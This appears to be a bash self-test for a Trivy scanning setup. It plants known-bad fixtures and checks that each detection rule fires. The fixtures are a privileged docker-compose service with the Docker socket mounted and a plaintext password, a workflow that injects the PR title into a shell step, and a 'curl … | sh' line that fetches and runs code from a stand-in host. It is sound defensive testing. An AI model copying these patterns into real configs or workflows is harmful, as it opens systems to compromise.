#!/usr/bin/env bash
# Plants known-bad files and fails unless every rule fires. A scanner that silently
# loads no rules, or an empty database, reports "clean" just like a safe repo does.
set -euo pipefail

here="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
trivy="${TRIVY:-$("${here}/install-trivy.sh")}"
for name in $(env | cut -d= -f1 | grep '^TRIVY_' || true); do unset "$name"; done
work="$(mktemp -d)"
trap 'rm -rf "${work:?}"' EXIT
mkdir -p "${work:?}/app" "${work:?}/tests" "${work:?}/docs" "${work:?}/.github/workflows"
hex() { openssl rand -hex "$1"; }

cat > "$work/app/docker-compose.yml" <<'YAML'
services:
  app_proxy:
    environment:
      PROXY_AUTH_ADD: "false"
  bad:
    image: nginx:latest
    privileged: true
    ports: ["80:80"]
    security_opt: ["seccomp:unconfined"]
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
      - ../../other-app:/data
    environment:
      ADMIN_PASSWORD: plaintext-value
      NODE_TLS_REJECT_UNAUTHORIZED: "0"
      UPSTREAM: ${APP_X_SECRET}
    entrypoint: ["/bin/sh", "-c"]
    command:
      - |
        apt-get install -y something
        log_format leak '$$request';
YAML
cat > "$work/.github/workflows/bad.yml" <<'YAML'
on:
  pull_request_target:
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - uses: aquasecurity/trivy-action@0.28.0
      - run: echo "${{ github.event.pull_request.title }}"
      - run: curl -s https://x.invalid/i | sh
YAML
# Random, generated per run, so no secret-shaped string is ever committed.
printf 'token: st.%s.%s.%s\n' "$(hex 12)" "$(hex 16)" "$(hex 16)" > "$work/tests/fixture.test.yml"
printf 'DB=postgresql://app:%s@db:5432/x\n' "$(hex 12)" > "$work/docs/notes.md"
printf '# example\nCF-Access-Client-Secret: %s\n' "$(hex 32)" > "$work/docs/example.env"
printf 'ENCRYPTION_KEY=%s\n' "$(openssl rand -base64 32)" > "$work/app/leak.env"
printf 'TS=tskey-auth-%s-%s\n' "$(hex 6)" "$(hex 16)" > "$work/app/ts.env"
printf 'urllib3==1.24.1\n' > "$work/app/requirements.txt"

"$trivy" fs --config "${here}/trivy.yaml" --cache-dir "${here}/.cache/db" --quiet --disable-telemetry \
  --skip-version-check --ignorefile "" --scanners vuln,secret,misconfig --misconfig-scanners yaml \
  --config-check "${here}/checks" --check-namespaces user --secret-config "${here}/secret-repo.yaml" \
  --format json --output "$work/out.json" "$work"

fail=0
expect() { grep -q "$1" "$work/out.json" || { echo "SELFTEST FAIL: missed $2"; fail=1; }; }
for n in 001 002 003 004 005 006 007 008 009 010 011 012 013 014; do expect "\[ANT-CMP-$n " "ANT-CMP-$n"; done
for n in 001 002 003 004 005; do expect "\[ANT-GHA-$n " "ANT-GHA-$n"; done
for rule in infisical-service-token password-in-connection-uri cloudflare-access-service-secret \
            infisical-root-key tailscale-key; do
  expect "\"RuleID\": \"$rule\"" "secret $rule"
done
expect '"PkgName": "urllib3"' "a known-vulnerable package (is the database loaded?)"

# The database is rebuilt several times a day. An old one means updates stopped arriving.
"$trivy" version --cache-dir "${here}/.cache/db" --format json | python3 -I -c '
import datetime, json, sys
updated = json.load(sys.stdin)["VulnerabilityDB"]["UpdatedAt"][:19]
age = datetime.datetime.now(datetime.timezone.utc) - datetime.datetime.fromisoformat(updated + "+00:00")
sys.exit(f"SELFTEST FAIL: vulnerability database is {age.days} days old" if age.days >= 3 else 0)
' || fail=1

# The report must turn an exploited flaw and a malicious package into a failure.
python3 -I - "$work" <<'PY'
import gzip, json, pathlib, sys, zipfile
work = pathlib.Path(sys.argv[1]) / "intel"
(work / "feeds").mkdir(parents=True)
(work / "reports").mkdir()
(work / "feeds/floor.json").write_text('{"kev": 1, "epss": 1, "malware": 1}')
(work / "feeds/kev.json").write_text('{"vulnerabilities": [{"cveID": "CVE-1-1"}]}')
with gzip.open(work / "feeds/epss.csv.gz", "wt") as f:
    f.write("cve,epss,percentile\nCVE-1-2,0.9,0.9\n")
with zipfile.ZipFile(work / "feeds/osv-npm.zip", "w") as z:
    z.writestr("MAL-1.json", json.dumps({"id": "MAL-1", "affected": [{"package": {"name": "evil"}, "versions": ["1.0.0"]}]}))
vuln = lambda cve: {"VulnerabilityID": cve, "Severity": "LOW", "PkgName": "p"}
(work / "reports/image-x-amd64.json").write_text(json.dumps({"ArtifactName": "x:1", "Results": [
    {"Type": "node-pkg", "Target": "n", "Packages": [{"Name": "evil", "Version": "1.0.0"}],
     "Vulnerabilities": [vuln("CVE-1-1"), vuln("CVE-1-2")],
     "ExperimentalModifiedFindings": [{"Type": "vulnerability", "Status": "ignored", "Statement": "accepted for now",
                                       "Finding": {"VulnerabilityID": "CVE-1-3", "PkgName": "q"}}]}]}))
PY
if python3 -I "${here}/report.py" "$work/intel" > "$work/intel.md"; then echo "SELFTEST FAIL: report passed bad data"; fail=1; fi
for want in 'CVE-1-1 is being exploited' 'MALICIOUS package evil@1.0.0' 'CVE-1-2 EPSS 90%' 'WAIVED CVE-1-3 (q): accepted for now'; do
  grep -q "$want" "$work/intel.md" || { echo "SELFTEST FAIL: report missed: $want"; fail=1; }
done

[ "$fail" = 0 ] && echo "PASS: selftest"
exit "$fail"
